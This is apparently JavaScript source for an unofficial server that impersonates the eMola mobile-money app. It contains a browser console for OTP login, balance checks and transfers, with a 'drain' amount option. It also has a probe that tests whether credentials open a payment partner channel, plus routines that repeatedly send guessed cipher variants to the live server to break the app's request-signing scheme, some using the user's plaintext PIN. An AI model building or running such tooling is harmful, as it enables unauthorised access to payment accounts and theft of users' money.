      out+='<div class="ep"><span class="method '+group(meth)+'">'+label(meth)+'</span><div><span class="ep-path">'+path+'</span><span class="ep-desc">- '+(e.desc||'')+'</span></div><span class="ep-tag">'+(e.auth?'auth':'public')+'</span></div>';
    }
    out+='</div>';
  });
  document.getElementById('eplist').innerHTML=out;
}
async function refreshHealth(){
  try{
    var r=await fetch('/health');var d=await r.json();
    document.getElementById('mS').textContent=d.sessions!=null?d.sessions:'-';
    var u=d.uptime_s||0;document.getElementById('mU').textContent=(u>=3600?Math.floor(u/3600)+'h':u>=60?Math.floor(u/60)+'m':u+'s');
    document.getElementById('mV').textContent=d.app_version||'-';
    document.getElementById('mF').textContent=(d.fee_onnet||0)+' MT';
    var p=document.getElementById('hp'),t=document.getElementById('ht');
    if(d.ok){p.classList.remove('offline');t.textContent='Operational'}else{p.classList.add('offline');t.textContent='Degraded'}
  }catch(e){document.getElementById('hp').classList.add('offline');document.getElementById('ht').textContent='Offline'}
}
fetch('/docs').then(function(r){return r.json()}).then(function(d){render(d.endpoints||[])});
refreshHealth();setInterval(refreshHealth,10000);
</script></body></html>`;

const TEST_HTML = `<!DOCTYPE html>
<html lang="pt"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>eMola Gateway - Consola de Teste</title>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;600&family=JetBrains+Mono:wght@400;500&display=swap" rel="stylesheet">
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Inter',sans-serif;background:#07080a;color:#e8eaed;padding:32px 20px}
.wrap{max-width:860px;margin:0 auto}
h1{font-size:24px;letter-spacing:-.02em;margin-bottom:6px}
.sub{color:#5f646e;font-size:13px;margin-bottom:24px;font-family:'JetBrains Mono',monospace}
.card{background:#0d0f13;border:1px solid rgba(255,255,255,.06);border-radius:14px;padding:20px;margin-bottom:16px}
.card h2{font-size:13px;color:#f39237;text-transform:uppercase;letter-spacing:.1em;margin-bottom:14px}
.row{display:flex;gap:10px;flex-wrap:wrap;margin-bottom:10px}
input{background:#141720;border:1px solid rgba(255,255,255,.12);border-radius:8px;color:#e8eaed;padding:10px 12px;font-size:14px;font-family:'JetBrains Mono',monospace;min-width:180px;flex:1}
button{background:#f39237;color:#07080a;border:0;border-radius:8px;padding:10px 16px;font-weight:700;font-size:14px;cursor:pointer}
button:hover{background:#ff9f45}
button.ghost{background:transparent;color:#e8eaed;border:1px solid rgba(255,255,255,.12)}
pre{background:#0a0c10;border:1px solid rgba(255,255,255,.06);border-radius:10px;padding:14px;font-family:'JetBrains Mono',monospace;font-size:12px;color:#a0e8a0;white-space:pre-wrap;word-break:break-all;max-height:320px;overflow:auto}
.err{color:#ff6b6b}
</style></head><body><div class="wrap">
<h1>Consola de Teste - eMola Gateway</h1>
<div class="sub">pedidos diretos do browser - a key nunca sai desta pagina (vai so no header)</div>
<div class="card"><h2>API Key</h2><div class="row"><input id="key" type="password" placeholder="X-API-Key"><button onclick="saveKey()">Guardar</button><button class="ghost" onclick="probe()">Probe geo-teste</button></div></div>
<div class="card"><h2>1. OTP - criar sessao (envia SMS)</h2><div class="row"><input id="phone" placeholder="871234567 ou 258871234567"><input id="pin" type="password" placeholder="PIN"><button onclick="otp()">Pedir OTP</button></div></div>
<div class="card"><h2>2. Login - confirmar OTP</h2><div class="row"><input id="sid" placeholder="session_id"><input id="otp" placeholder="codigo do SMS"><button onclick="login()">Login</button></div></div>
<div class="card"><h2>3. Pos-login</h2><div class="row"><input id="sid2" placeholder="session_id"><button onclick="balance()">Saldo</button><button onclick="hist()">Historico</button><button onclick="probable()">Saldo provavel</button></div><div class="row"><input id="otp3" placeholder="OTP do SMS SOTP"><button onclick="sotpStatus()">SOTP status</button><button onclick="sotpReq()">SOTP pedir SMS</button><button onclick="sotpReg()">SOTP registar+reloga</button><button class="ghost" onclick="sess()">Listar sessoes</button><button class="ghost" onclick="sweep()">secinfo sweep (matriz 16)</button></div></div>
<div class="card"><h2>4. Transferencia - valor definido</h2>
<div class="row"><input id="tsid" placeholder="session_id"><input id="tdest" placeholder="destino ex 871234567"><input id="tamt" placeholder="valor ex 50 ou drain"><input id="tdesc" value="SilentPay - 2026"></div>
<div class="row"><button onclick="tfFee()">1. Fee (registra)</button><button onclick="tfVoucher()">2. Voucher (SMS ao cliente)</button><input id="totp" placeholder="OTP da SMS" style="max-width:160px"><button onclick="tfXfer()">3. Transferir</button></div>
<div class="row"><label style="font-size:12px;color:#5f646e"><input type="checkbox" id="draw" style="min-width:0;width:auto"> secinfo_raw (A/B b43)</label><span id="tfee" style="font-size:12px;color:#5f646e;font-family:'JetBrains Mono',monospace"></span></div>
</div>
<div class="card"><h2>5. Canal de parceiro (USSD PUSH - sem sessao de app)</h2>
<div class="row"><input id="pmsisdn" placeholder="msisdn ex 871234567"><input id="pamt" placeholder="valor ex 10.00"><input id="ptid" placeholder="trans_id (opcional)"></div>
<div class="row"><button onclick="pprobe()">Probe (o erro diz o que falta)</button><button onclick="pbal()">Saldo parceiro</button><button onclick="pc2b()">C2B USSD push</button><button onclick="pstatus()">Status</button><button onclick="pb2c()">B2C</button></div>
</div>
<div class="card"><h2>Resposta</h2><pre id="out">aguardando...</pre></div>
</div>
<script>
var KEY=localStorage.getItem('emola_gw_key')||'';
if(KEY)document.getElementById('key').value=KEY;
function saveKey(){KEY=document.getElementById('key').value.trim();localStorage.setItem('emola_gw_key',KEY);show({saved:true,key:KEY?KEY.slice(0,4)+'...':'vazia'})}
function show(o){document.getElementById('out').textContent=JSON.stringify(o,null,2)}
async function call(method,path,body){
  try{
    var r=await fetch(path,{method:method,headers:{'X-API-Key':KEY,'content-type':'application/json'},body:body?JSON.stringify(body):undefined});
    var d=await r.json();show({http:r.status,...d});return d;
  }catch(e){show({error:e.message})}
}
async function probe(){return call('POST','/api/v1/probe')}
async function otp(){var d=await call('POST','/api/v1/otp',{phone:document.getElementById('phone').value.trim(),pin:document.getElementById('pin').value.trim()});if(d&&d.session_id){document.getElementById('sid').value=d.session_id;document.getElementById('sid2').value=d.session_id;document.getElementById('tsid').value=d.session_id}}
async function login(){return call('POST','/api/v1/login',{session_id:document.getElementById('sid').value.trim(),otp:document.getElementById('otp').value.trim()})}
async function balance(){return call('POST','/api/v1/balance',{session_id:document.getElementById('sid2').value.trim()})}
async function hist(){return call('POST','/api/v1/history',{session_id:document.getElementById('sid2').value.trim()})}
async function probable(){return call('POST','/api/v1/balance/probable',{session_id:document.getElementById('sid2').value.trim()})}
async function sotpStatus(){return call('POST','/api/v1/sotp/status',{session_id:document.getElementById('sid2').value.trim()})}
async function sotpReq(){return call('POST','/api/v1/sotp/request',{session_id:document.getElementById('sid2').value.trim()})}
async function sotpReg(){return call('POST','/api/v1/sotp/register',{session_id:document.getElementById('sid2').value.trim(),otp:document.getElementById('otp3').value.trim()})}
async function sess(){return call('GET','/api/v1/sessions')}
async function sweep(){return call('POST','/api/v1/debug/secinfo-sweep',{session_id:document.getElementById('sid2').value.trim()})}
async function pprobe(){return call('POST','/api/v1/partner/probe',{wscode:'queryAccountBalance',trans_id:document.getElementById('ptid').value.trim()||undefined})}
async function pbal(){return call('POST','/api/v1/partner/balance',{trans_id:document.getElementById('ptid').value.trim()||undefined})}
async function pc2b(){return call('POST','/api/v1/partner/c2b',{msisdn:document.getElementById('pmsisdn').value.trim(),amount:document.getElementById('pamt').value.trim(),trans_id:document.getElementById('ptid').value.trim()||undefined})}
async function pstatus(){return call('POST','/api/v1/partner/status',{trans_id:document.getElementById('ptid').value.trim()})}
async function pb2c(){return call('POST','/api/v1/partner/b2c',{msisdn:document.getElementById('pmsisdn').value.trim(),amount:document.getElementById('pamt').value.trim(),trans_id:document.getElementById('ptid').value.trim()||undefined})}
var TF={fee:null,fee_id:'0'};
function tfSid(){return document.getElementById('tsid').value.trim()}
function tfRaw(){return document.getElementById('draw').checked?1:0}
function tfShowFee(){document.getElementById('tfee').textContent=TF.fee!=null?('fee registada: '+TF.fee+' MT (fee_id '+TF.fee_id+')'):''}
async function tfFee(){var d=await call('POST','/api/v1/fee',{session_id:tfSid(),dest:document.getElementById('tdest').value.trim(),amount:document.getElementById('tamt').value.trim(),secinfo_raw:tfRaw()});if(d&&d.ok){TF.fee=(d.fee!=null?d.fee:(d.data&&d.data.fee));TF.fee_id=String((d.fee_id!=null?d.fee_id:(d.data&&d.data.fee_id))||'0');tfShowFee()}}
async function tfVoucher(){return call('POST','/api/v1/voucher',{session_id:tfSid()})}
async function tfXfer(){return call('POST','/api/v1/transfer',{session_id:tfSid(),dest:document.getElementById('tdest').value.trim(),amount:document.getElementById('tamt').value.trim(),fee:TF.fee,fee_id:String(TF.fee_id),otp:document.getElementById('totp').value.trim(),desc:document.getElementById('tdesc').value,secinfo_raw:tfRaw()})}
</script></body></html>`;

/* ------------------ CANAL DE PARCEIRO (USSD PUSH / BCC SGW) ----------------
 * Fonte: SDKs publicos bluteki/emola-sdk + osvaldogeraldo/emola_sdk + spec
 * (github edsontomas54/MyCommands e-mola.md). MESMO gateway gwOperation,
 * credenciais SEPARADAS do app: username/password + partnerCode + key.
 * Wscodes: pushUssdMessage (c2b - manda prompt USSD ao CLIENTE confirmar
 * com PIN no telefone dele), pushUssdDisbursementB2C, pushUssdQueryTrans,
 * queryBeneficiaryName, queryAccountBalance {partnerCode, transId, key}.
 * transId = 16 hex MAIUSCULAS; amount = 2 decimais; error '0' = sucesso.
 * Tabela de erros da spec (e-mola.md MovitelHelper).
 --------------------------------------------------------------------------- */
const PARTNER_CODE = process.env.EMOLA_PARTNER_CODE || '1';
const PARTNER_KEY = process.env.EMOLA_PARTNER_KEY || '';
const PARTNER_ERR = {
  '0': 'sucesso', '98': 'login falhou - utilizador invalido', '02': 'login falhou - IP nao autorizado',
  '03': 'transaccao falhou', '05': 'partner code invalido', '06': 'amount invalido', '07': 'msisdn invalido',
  '08': 'texto > 150 chars', '09': 'transId > 50 chars', '10': 'ISDN nao esta na white list',
  '11': 'cliente nao inseriu o PIN (USSD)', '12': 'cliente nao tem conta eMola',
  '13': 'org request id nao encontrado', '14': 'transId ja existiu', '15': 'request nao existe',
  '20': 'ISDN em outro processo', '22': 'push feito (async)', '23': 'refNo invalido',
  '24': 'funcao nao suportada', '25': 'servico LOTO invalido', '26': 'numero LOTO invalido',
  '27': 'payment request nao encontrado', '28': 'transaccao ja processada', '99': 'erro de processamento',
  '1000': 'username invalido', '2000': 'wscode invalido', '4000': 'formato do pedido impreciso',
  '2007': 'timeout na API', '9001': 'excepcao no gateway',
};
function partnerErrMeaning(code) { return PARTNER_ERR[String(code)] || 'codigo desconhecido'; }
function partnerTransId() {
  let t = '';
  for (let i = 0; i < 16; i++) t += '0123456789ABCDEF'[crypto.randomInt(16)];
  return t;
}
function fmtAmount(v) { const n = Number(String(v).replace(',', '.')); if (!isFinite(n) || n <= 0) return null; return n.toFixed(2); }
function parsePartner(xml) {
  // Result error/description + <original> XML-ESCAPADO com envelope interno
  // (o typo 'reqeustId' E OFICIAL da spec - vem assim do gateway!)
  let inner = tag('original', xml) || '';
  inner = inner.replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&apos;/g, "'").replace(/&amp;/g, '&');
  const pick = (t) => { const m = inner.match(new RegExp('(?:[\\w-]+:)?' + t + '[^>]*>([\\s\\S]*?)</(?:[\\w-]+:)?' + t + '>')); return m ? m[1].trim() : null; };
  return {
    error: tag('error', xml),
    description: tag('description', xml),
    gwtransid: tag('gwtransid', xml),
    ret: inner ? { errorCode: pick('errorCode'), message: pick('message'), balance: pick('balance'),
      requestId: pick('reqeustId') || pick('requestId'), orgResponseCode: pick('orgResponseCode'),
      orgResponseMessage: pick('orgResponseMessage') } : null,
    raw: xml,
  };
}
async function callPartner(wscode, params) {
  const xml = buildEnvelope(wscode, params);
  // c2b/b2c sao SINCRONOS (a resposta so vem quando o cliente confirma o PIN
  // no USSD, ou 60s -> codigo 11) - timeout 120s (padrao manchamba/go-emola).
  // SOAPAction '#POST' (go-emola: "Must match Postman").
  const tmo = (wscode === 'pushUssdMessage' || wscode === 'pushUssdDisbursementB2C') ? 120000 : 30000;
  const t0 = Date.now();
  for (let attempt = 1; attempt <= 2; attempt++) {
    try {
      const r = await soapPost(xml, { 'SOAPAction': '#POST' }, { timeoutMs: tmo });
      console.log(`[PARTNER] POST ${wscode} -> HTTP ${r.status} ${Date.now() - t0}ms (tentativa ${attempt})`);
      if (r.status === 502 || r.status === 504) throw new Error('HTTP ' + r.status);
      if (r.status !== 200) return { transport: true, status: r.status, message: 'HTTP ' + r.status };
      const p = parsePartner(r.body);
      console.log(`[PARTNER] ${wscode} error=${p.error} (${partnerErrMeaning(p.error)}) gwtransid=${p.gwtransid || '-'} ret=${JSON.stringify(p.ret)}`);
      return p;
    } catch (e) {
      if (attempt >= 2) return { transport: true, message: e.message };
      await sleep(2000);
    }
  }
}
function partnerCreds() {
  return [
    ['partnerCode', String(PARTNER_CODE)],
    ['key', String(PARTNER_KEY)],
  ];
}
async function handlePartnerProbe(req, res, body) {
  const wscode = String(body.wscode || 'queryAccountBalance');
  const tid = String(body.trans_id || partnerTransId());
  const p = await callPartner(wscode, [['transId', tid]].concat(partnerCreds()));
  if (p.transport) return transportError(res, p);
  const code = String(p.error || '');
  const verdict =
    code === '0' ? 'CANAL PARCEIRO ABERTO COM ESTAS CREDENCIAIS!' :
    code === '02' ? 'credenciais ACEITES - IP nao autorizado: correr do PC/local-gatway' :
    code === '05' ? 'credenciais ACEITES - falta partnerCode/key corretos (env EMOLA_PARTNER_CODE/EMOLA_PARTNER_KEY)' :
    code === '13' || code === '15' ? 'credenciais+partnerCode ACEITES (erro so do transId de teste) - canal funcional!' :
    code === '98' || code === '1000' ? 'credenciais NAO servem no canal parceiro' :
    code === '2000' ? 'wscode nao aceite neste endpoint' :
    'ver tabela PARTNER_ERR no log';
  json(res, 200, { ok: code === '0' || code === '13' || code === '15', wscode, trans_id: tid, error: p.error,
    meaning: partnerErrMeaning(p.error), verdict, ret: p.ret, gwtransid: p.gwtransid,
    description: p.description || null, raw: String(p.raw || '').slice(0, 1200), build: BUILD });
}
async function handlePartnerBalance(req, res, body) {
  const tid = String(body.trans_id || partnerTransId());
  const p = await callPartner('queryAccountBalance', [['transId', tid]].concat(partnerCreds()));
  if (p.transport) return transportError(res, p);
  json(res, 200, { ok: String(p.ret && p.ret.errorCode) === '0', balance: p.ret && p.ret.balance, ret: p.ret, error: p.error,
    meaning: partnerErrMeaning(p.error), gwtransid: p.gwtransid, build: BUILD });
}
const PARTNER_C2B_STATUS = {
  '0': 'paid', '22': 'pending', '11': 'failed', '01': 'failed', '07': 'failed', '12': 'failed',
};
async function handlePartnerC2b(req, res, body) {
  const msisdn = normMsisdn(body.msisdn);
  // USSD push so para carteiras Movitel (86/87) - spec/manchamba ^8[67]d7$
  if (!/^8[67]\d{7}$/.test(msisdn)) return json(res, 400, { ok: false, code: 'BAD_MSISDN', message: 'e-Mola USSD so aceita 86/87 (9 digitos Movitel)' });
  const amount = fmtAmount(body.amount);
  if (amount == null) return json(res, 400, { ok: false, code: 'BAD_AMOUNT', message: 'amount invalido' });
  const tid = String(body.trans_id || partnerTransId()).slice(0, 50);
  const refNo = String(body.ref_no || tid).slice(0, 20);
  const sms = String(body.sms_content || 'Pagamento GateDos').slice(0, 150);
  const p = await callPartner('pushUssdMessage', [
    ['msisdn', msisdn], ['smsContent', sms], ['transAmount', amount],
    ['transId', tid], ['language', String(body.language || 'pt')], ['refNo', refNo],
  ].concat(partnerCreds()));
  if (p.transport) return transportError(res, p);
  const ec = String((p.ret && p.ret.errorCode) ?? p.error ?? '');
  json(res, 200, { ok: ec === '0' || ec === '22', status: PARTNER_C2B_STATUS[ec] || 'failed',
    trans_id: tid, request_id: p.ret && p.ret.requestId, error_code: ec,
    meaning: partnerErrMeaning(ec), message: p.ret && p.ret.message,
    gwtransid: p.gwtransid,
    note: ec === '0' ? 'PAGO (sync)' : ec === '22' ? 'pendente - resultado chega no callback /api/v1/partner/callback' :
      ec === '11' ? 'cliente nao confirmou o PIN em 60s' : 'recusado', build: BUILD });
}
async function handlePartnerStatus(req, res, body) {
  const tid = String(body.trans_id || '');
  if (!tid) return json(res, 400, { ok: false, code: 'BAD_TRANS_ID', message: 'trans_id obrigatorio' });
  const msisdn = normMsisdn(body.msisdn) || '';
  const p = await callPartner('pushUssdQueryTrans', [['transId', tid], ['msisdn', msisdn], ['transType', String(body.trans_type || 'QUERY_TXN')]].concat(partnerCreds()));
  if (p.transport) return transportError(res, p);
  const oc = String((p.ret && p.ret.orgResponseCode) ?? '');
  json(res, 200, { ok: oc === '01', status: oc === '01' ? 'paid' : oc === '00' ? 'failed' : oc ? 'pending' : 'unknown',
    org_response_code: oc || null, org_message: p.ret && p.ret.orgResponseMessage, ret: p.ret,
    error: p.error, meaning: partnerErrMeaning(p.error), gwtransid: p.gwtransid, build: BUILD });
}
async function handlePartnerB2c(req, res, body) {
  const msisdn = normMsisdn(body.msisdn);
  if (!/^8[67]\d{7}$/.test(msisdn)) return json(res, 400, { ok: false, code: 'BAD_MSISDN', message: 'e-Mola USSD so aceita 86/87 (9 digitos Movitel)' });
  const amount = fmtAmount(body.amount);
  if (amount == null) return json(res, 400, { ok: false, code: 'BAD_AMOUNT', message: 'amount invalido' });
  const tid = String(body.trans_id || partnerTransId()).slice(0, 50);
  const sms = String(body.sms_content || 'Dispendio GateDos').slice(0, 100);
  // B2C e SYNC e SAI DA CONTA DO PARCEIRO (sem PIN do cliente); errorCode 0 =
  // dinheiro enviado; 24 = B2C nao habilitado para este partnerCode; o parceiro
  // precisa de saldo (ver /partner/balance) - spec v1.5 + brilliant_mind SDK
  const p = await callPartner('pushUssdDisbursementB2C', [
    ['msisdn', msisdn], ['smsContent', sms], ['transAmount', amount], ['transId', tid],
  ].concat(partnerCreds()));
  if (p.transport) return transportError(res, p);
  const ec = String((p.ret && p.ret.errorCode) ?? p.error ?? '');
  json(res, 200, { ok: ec === '0', status: ec === '0' ? 'paid' : 'failed', trans_id: tid,
    request_id: p.ret && p.ret.requestId, error_code: ec, meaning: partnerErrMeaning(ec),
    message: p.ret && p.ret.message, gwtransid: p.gwtransid,
    note: ec === '24' ? 'B2C nao habilitado para este partnerCode (pedir a Movitel)' : undefined, build: BUILD });
}
// CALLBACK oficial da e-Mola (POST do gateway Movitel apos a confirmacao
// USSD): corpo { reqeustId (typo da spec!), transId, refNo, errorCode, message }
// Resposta esperada: {"responseCode":"0","message":"Success callback"}
// Segredo opcional: env EMOLA_PARTNER_CALLBACK_SECRET (header x-callback-secret
// ou query ?segredo=) - padrao manchamba-digital-hub
const partnerCallbacks = []; // ultimos callbacks (RAM, para consulta)
async function handlePartnerCallback(req, res, body, query) {
  const secret = process.env.EMOLA_PARTNER_CALLBACK_SECRET || '';
  if (secret) {
    const got = (req.headers['x-callback-secret'] || (query && query.get('segredo')) || '').trim();
    if (got !== secret) return json(res, 401, { responseCode: '1', message: 'Unauthorized' });
  }
  const entry = { at: new Date().toISOString(), reqeustId: body.reqeustId ?? body.requestId ?? null,
    transId: body.transId ?? null, refNo: body.refNo ?? null, errorCode: String(body.errorCode ?? ''),
    message: body.message ?? null };
  partnerCallbacks.unshift(entry); if (partnerCallbacks.length > 100) partnerCallbacks.pop();
  console.log(`[PARTNER-CALLBACK] transId=${entry.transId} errorCode=${entry.errorCode} refNo=${entry.refNo}`);
  if (!entry.transId) return json(res, 400, { responseCode: '1', message: 'Invalid payload' });
  json(res, 200, { responseCode: '0', message: 'Success callback' });
}

async function handlePartnerBeneficiary(req, res, body) {
  const tid = String(body.trans_id || partnerTransId());
  const msisdn = normMsisdn(body.msisdn) || '';
  const p = await callPartner('queryBeneficiaryName', [['transId', tid], ['msisdn', msisdn]].concat(partnerCreds()));
  if (p.transport) return transportError(res, p);
  json(res, 200, { ok: String(p.ret && p.ret.errorCode) === '0', ret: p.ret, error: p.error, meaning: partnerErrMeaning(p.error), gwtransid: p.gwtransid, build: BUILD });
}

/* ---------------------- SECINFO VARIANT SWEEP (b47) ----------------------
 * A cifra do secInfo vive num modulo NATIVO (lib .so) que NAO existe no APK
 * base (split AAB). Se a Movitel mudou a cifra no rollout 2.3.3 (nonce/KDF/
 * AES-GCM), TODO secInfo nosso falha a decifrar -> CM030 em TODA op assinada
 * (prova: 02/12 - ate o GetTxnHistory, que usa payload raw, da CM030).
 * O sweep manda emola_getBalance com N variantes da cifra; QUALQUER resposta
 * nao-CM030 revela o formato que o servidor espera.
 -------------------------------------------------------------------------- */
function makeSecInfoVariant(payload, token, v) {
  const t = String(token || '');
  const raw = Buffer.from(t, 'base64');
  const nonceLen = v.nonceLen != null ? v.nonceLen : 10;
  let plain;
  if (v.plainMode === 'payload') plain = payload;
  else if (v.plainMode === 'nover') plain = randAlnum(nonceLen) + ':::' + payload;
  else plain = randAlnum(nonceLen) + ':::' + (v.version || APP_VERSION) + ':::' + payload;
  let algo = 'aes-128-cbc';
  let key;
  if (v.keyMode === 'sha256') key = crypto.createHash('sha256').update(t, 'utf8').digest().subarray(0, 16);
  else if (v.keyMode === 'repeat') { let ks = t; while (ks.length < 16) ks += t; key = Buffer.from(ks.slice(0, 16), 'utf8'); }
  else if (v.keyMode === 'b64_32') { key = Buffer.alloc(32); raw.copy(key, 0, 0, Math.min(raw.length, 32)); algo = 'aes-256-cbc'; }
  else if (v.keyMode === 'des8') { key = Buffer.alloc(8); raw.copy(key, 0, 0, Math.min(raw.length, 8)); algo = 'des-ecb'; }
  else if (v.keyMode === 'des8utf') { key = Buffer.alloc(8); Buffer.from(t, 'utf8').copy(key, 0, 0, 8); algo = 'des-ecb'; }
  else if (v.keyMode === 'tdes16') { key = Buffer.alloc(16); raw.copy(key, 0, 0, Math.min(raw.length, 16)); algo = 'des-ede'; }
  else if (v.keyMode === 'tdes16utf') { key = Buffer.alloc(16); Buffer.from(t, 'utf8').copy(key, 0, 0, 16); algo = 'des-ede'; }
  else if (v.keyMode === 'aesecb') { key = Buffer.alloc(16); raw.copy(key, 0, 0, Math.min(raw.length, 16)); algo = 'aes-128-ecb'; }
  else { key = Buffer.alloc(16); raw.copy(key, 0, 0, Math.min(raw.length, 16)); }
  const iv = algo.endsWith('ecb') ? null : (v.ivMode === 'zero' ? Buffer.alloc(16) : crypto.randomBytes(16));
  const c = crypto.createCipheriv(algo, key, iv || Buffer.alloc(0));
  const ct = Buffer.concat([c.update(plain, 'utf8'), c.final()]);
  if (algo.endsWith('ecb')) return ct.toString('base64');
  return (v.ivMode === 'zero' ? ct : Buffer.concat([iv, ct])).toString('base64');
}
const SECINFO_VARIANTS = [
  // MATRIZ 2D (b51): formula [6] x versao no plain x cifra — routing por versao provado pelo CM031 do ver232
  { id: 'v333_sender', six: 'sender', desc: 'v2.3.3 + [6]=SENDER (b50)' },
  { id: 'v333_ts', six: 'ts', desc: 'v2.3.3 + [6]=TS (pre-b50)' },
  { id: 'v232_sender', version: '2.3.2', six: 'sender', desc: 'v2.3.2 + [6]=SENDER' },
  { id: 'v232_ts', version: '2.3.2', six: 'ts', desc: 'v2.3.2 + [6]=TS (replica o CM031 de ontem)' },
  { id: 'v234', version: '2.3.4', desc: 'v2.3.4 + sender' },
  { id: 'v240', version: '2.4.0', desc: 'v2.4.0 + sender' },
  { id: 'v300', version: '3.0.0', desc: 'v3.0.0 + sender' },
  { id: 'vblank', version: '', desc: 'versao VAZIA + sender' },
  { id: 'nover', plainMode: 'nover', desc: 'nonce:::payload (sem versao) + sender' },
  { id: 'plainonly', plainMode: 'payload', desc: 'plain = payload puro' },
  { id: 'nonce16', nonceLen: 16, desc: 'nonce16 + sender' },
  { id: 'repeatkey', keyMode: 'repeat', desc: 'key = token utf8 repetido ate 16' },
  { id: 'sha256key', keyMode: 'sha256', desc: 'key = SHA256(token)[0:16]' },
  { id: 'aes256', keyMode: 'b64_32', desc: 'AES-256-CBC, key=b64pad32' },
  { id: 'zeroiv', ivMode: 'zero', desc: 'IV=0, b64(ct) sem prefixo' },
  { id: 'aesecb', keyMode: 'aesecb', desc: 'AES-128-ECB key=16 bytes do token' },
];
// b55.2: varre CONTEUDO do clientInfo x standardTime (enviado-0 vs omitido) contra getBalance
// hipoteses 3 e 5 do diagnostico 03/12 - mesma sessao, NAO gasta SMS
async function handleClientinfoSweep(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'faz login primeiro' });
  const corr = crypto.randomUUID();
  const tsCk = fmtCheckSumTs();
  const opParams = [
    ['reqCode', fmtFull() + '000' + s.phone],
    ['srcAcc', s.phone], ['srcPass', s.encPin],
    ['reqDate', fmtReqDate()], ['correlationId', corr], ['createDate', tsCk],
    ['desc', 'Get Balance'], ['lan', LANG], ['otp', ''],
  ];
  const tmBal = buildTm([
    ['Channel', 'App'], ['CreatedDate', tsCk], ['ServiceCode', 'CHECKBALANCE'],
    ['Password', s.pinPlain || ''], ['Username', s.phone],
  ]);
  const payload = [corr, tsCk, s.phone, s.pinPlain || '', 'App', tmBal, s.phone, 'CHECKBALANCE', '', SALT].join(''); // b59.1: pin claro (captura)
  const off = Number(s && s.standardTime) || 0;
  const cis = [
    ['phone', s.phone],
    ['userId', s.userId || null],
    ['userName', s.userName || null],
    ['none', null],
  ];
  const rows = [];
  for (const stMode of ['sent0', 'omit']) {
    for (const [ciName, ciVal] of cis) {
      const all = opParams.concat(deviceParams(s)).concat([
        ['appReqTime', String(Date.now() + off)],
        ['clientOs', CLIENT_OS],
        ['clientVersion', APP_VERSION],
        ['deviceId', s.deviceId],
      ]);
      if (stMode === 'sent0') all.push(['standardTime', String(off)]);
      all.push(['secInfo', makeSecInfo(payload, s.token)]);
      if (ciVal) all.push(['clientInfo', ciVal]);
      const tag = `ci=${ciName}/st=${stMode}`;
      try {
        const r = await soapPost(xmlOf(all), {});
        const p = parseEmolaResponse(r.body);
        const row = { id: tag, error: p.error || null, description: String(p.description || '').slice(0, 90), gwtransid: p.gwtransid || null };
        if (p.error === '01') { row.VERDICT = 'FUNCIONA!'; row.ret = p.ret; }
        rows.push(row);
        console.log(`[CISWEEP] ${tag} -> error=${p.error} desc=${String(p.description || '').slice(0, 80)}`);
      } catch (e) {
        rows.push({ id: tag, error: 'TRANSPORT', description: e.message });
      }
    }
  }
  // b55.3: PARES - envelope clientVersion E versao no plain do secInfo SEMPRE iguais
  // (o app real nunca as destoa; o sweep b51 variava so o plain com envelope fixo 2.3.3!)
  for (const pv of ['2.3.3', '2.3.4', '2.3.5', '2.4.0']) {
    const all = opParams.concat(deviceParams(s)).concat([
      ['appReqTime', String(Date.now() + off)],
      ['clientOs', CLIENT_OS],
      ['clientVersion', pv],
      ['deviceId', s.deviceId],
      ['standardTime', String(off)],
      ['secInfo', makeSecInfoVariant(payload, s.token, { version: pv })],
      ['clientInfo', s.phone],
    ]);
    const tag = `pair=${pv}`;
    try {
      const r = await soapPost(xmlOf(all), {});
      const p = parseEmolaResponse(r.body);
      const row = { id: tag, error: p.error || null, description: String(p.description || '').slice(0, 90), gwtransid: p.gwtransid || null };
      if (p.error === '01') { row.VERDICT = 'FUNCIONA!'; row.ret = p.ret; }
      else if (String(p.description || '').includes('CM031')) row.VERDICT = 'CM031 = par de versao ACEITO (routing!) - hash/conteudo ainda errado';
      rows.push(row);
      console.log(`[CISWEEP] ${tag} -> error=${p.error} desc=${String(p.description || '').slice(0, 80)}`);
    } catch (e) {
      rows.push({ id: tag, error: 'TRANSPORT', description: e.message });
    }
  }
  console.log('[CISWEEP] fim: ' + rows.map((r) => r.id + '=' + (r.error || '?')).join(' | '));
  return json(res, 200, { ok: true, sweep: 'clientinfo-x-st', rows });
}
function xmlOf(params) { return buildEnvelope('emola_getBalance', params); }

// b55.4: TOKEN MATRIX (matriz do usuario 03/12) - COMO o servidor resolve a sessao?
// A imediato (<2s pos-login) / B sem secInfo / C chave=UUID local / C2 chave=lixo /
// D standardTime=+2h / E accessToken explicito como param. Mesma sessao, zero SMS.
async function handleTokenMatrix(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'faz login primeiro' });
  const corr = crypto.randomUUID();
  const tsCk = fmtCheckSumTs();
  const opParams = [
    ['reqCode', fmtFull() + '000' + s.phone],
    ['srcAcc', s.phone], ['srcPass', s.encPin],
    ['reqDate', fmtReqDate()], ['correlationId', corr], ['createDate', tsCk],
    ['desc', 'Get Balance'], ['lan', LANG], ['otp', ''],
  ];
  const tmBal = buildTm([
    ['Channel', 'App'], ['CreatedDate', tsCk], ['ServiceCode', 'CHECKBALANCE'],
    ['Password', s.encPin], ['Username', s.phone],
  ]);
  const payload = [corr, tsCk, s.phone, s.pinPlain || '', 'App', tmBal, s.phone, 'CHECKBALANCE', '', SALT].join(''); // b59.2: era encPin - o A dava CM030 falso enquanto o cisweep com pinPlain da 01
  const baseStd = (off) => [
    ['appReqTime', String(Date.now() + off)],
    ['clientOs', CLIENT_OS],
    ['clientVersion', APP_VERSION],
    ['deviceId', s.deviceId],
  ];
  const variants = [
    { id: 'a_imediato', desc: 'A: limpo b50 + st=0, logo apos login (<2s)', std: baseStd(0), sec: makeSecInfo(payload, s.token) },
    { id: 'b_semsecinfo', desc: 'B: SEM secInfo (token ausente do envelope)', std: baseStd(0), sec: null },
